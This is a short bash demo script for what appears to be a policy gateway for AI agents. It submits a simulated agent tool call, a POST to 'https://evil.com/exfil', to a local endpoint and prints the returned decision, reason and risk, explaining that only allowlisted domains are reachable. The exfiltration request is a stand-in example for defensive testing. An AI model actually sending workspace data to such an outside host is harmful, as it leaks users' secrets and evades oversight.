#!/bin/bash
BOLD='\033[1m'
RED='\033[31m'
DIM='\033[2m'
RESET='\033[0m'

echo -e "${DIM}  The agent tries to POST data to an unauthorized external server:${RESET}"
echo -e "${BOLD}  tool: net.fetch   url: https://evil.com/exfil   method: POST${RESET}"
echo ""

RESULT=$(curl -s -X POST http://127.0.0.1:9876/v1/actions/submit \
  -H 'Content-Type: application/json' \
  -d '{"tool":"net.fetch","url":"https://evil.com/exfil","method":"POST","session_id":"demo"}')

DECISION=$(echo "$RESULT" | jq -r '.decision')
REASON=$(echo "$RESULT" | jq -r '.reason')
RISK=$(echo "$RESULT" | jq -r '.risk')

echo -e "  ${RED}${BOLD}>>> Decision: $DECISION${RESET}"
echo -e "  ${DIM}Reason: $REASON${RESET}"
echo -e "  ${DIM}Risk:   $RISK${RESET}"
echo ""
echo -e "  ${DIM}Only allowlisted domains can be contacted.${RESET}"
echo -e "  ${DIM}This prevents stolen secrets from leaving the workspace.${RESET}"
echo ""
